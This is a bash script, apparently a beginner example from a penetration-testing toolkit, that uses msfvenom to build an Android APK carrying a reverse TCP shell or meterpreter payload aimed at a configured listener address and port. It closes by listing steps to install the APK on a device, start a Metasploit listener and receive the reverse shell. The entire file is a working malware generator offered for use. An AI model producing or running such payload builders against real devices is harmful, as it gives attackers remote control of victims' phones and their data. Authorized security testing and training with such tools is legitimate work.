#!/bin/bash
################################################################################
# Example 1: Basic Payload Generation
#
# This example shows how to generate a simple reverse shell payload
# Perfect for beginners to understand the basics
################################################################################

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
RESET='\033[0m'

# ============================================================================
# CONFIGURATION
# ============================================================================

# Your local IP address (change this to your IP)
LHOST="192.168.1.100"

# Listen port
LPORT="4444"

# Output filename
OUTPUT_NAME="example_payload"

# Payload type (android/shell/reverse_tcp or android/meterpreter/reverse_tcp)
PAYLOAD="android/shell/reverse_tcp"

# ============================================================================
# FUNCTIONS
# ============================================================================

print_info() {
    echo -e "${BLUE}[*]${RESET} $1"
}

print_success() {
    echo -e "${GREEN}[✓]${RESET} $1"
}

print_error() {
    echo -e "${RED}[✗]${RESET} $1"
}

# ============================================================================
# MAIN
# ============================================================================

main() {
    clear

    echo -e "${BLUE}"
    echo "╔════════════════════════════════════════════════════════════╗"
    echo "║  EXAMPLE 1: Basic Payload Generation                      ║"
    echo "╚════════════════════════════════════════════════════════════╝"
    echo -e "${RESET}"

    # Check if msfvenom is available
    if ! command -v msfvenom &> /dev/null; then
        print_error "msfvenom not found. Please run: sudo ./setup.sh"
        exit 1
    fi

    # Create output directory
    mkdir -p ../output

    # Display configuration
    echo ""
    echo "Configuration:"
    echo "  LHOST:  $LHOST"
    echo "  LPORT:  $LPORT"
    echo "  Payload: $PAYLOAD"
    echo "  Output: ../output/${OUTPUT_NAME}.apk"
    echo ""

    # Confirmation
    read -p "Continue? (y/N) " -n 1 -r
    echo
    [[ ! $REPLY =~ ^[Yy]$ ]] && exit 0

    # Generate payload
    print_info "Generating payload..."
    echo ""

    if msfvenom -p "$PAYLOAD" \
        LHOST="$LHOST" \
        LPORT="$LPORT" \
        -a dalvik \
        --platform android \
        -o "../output/${OUTPUT_NAME}.apk" 2>&1; then

        echo ""
        print_success "Payload generated successfully!"
        echo ""

        # Display file info
        if [ -f "../output/${OUTPUT_NAME}.apk" ]; then
            local size=$(du -h "../output/${OUTPUT_NAME}.apk" | cut -f1)
            local md5=$(md5sum "../output/${OUTPUT_NAME}.apk" | cut -d' ' -f1)

            echo "File Information:"
            echo "  Location: ../output/${OUTPUT_NAME}.apk"
            echo "  Size: $size"
            echo "  MD5: $md5"
            echo ""
            print_success "Ready to use!"
        fi
    else
        print_error "Failed to generate payload"
        exit 1
    fi

    # Next steps
    echo ""
    echo "Next steps:"
    echo "  1. Transfer APK to test device"
    echo "  2. Install on Android device: adb install output/${OUTPUT_NAME}.apk"
    echo "  3. Set up listener in Metasploit"
    echo "  4. Run the app on device"
    echo "  5. Receive reverse shell"
    echo ""
}

# ============================================================================
# RUN
# ============================================================================

main "$@"
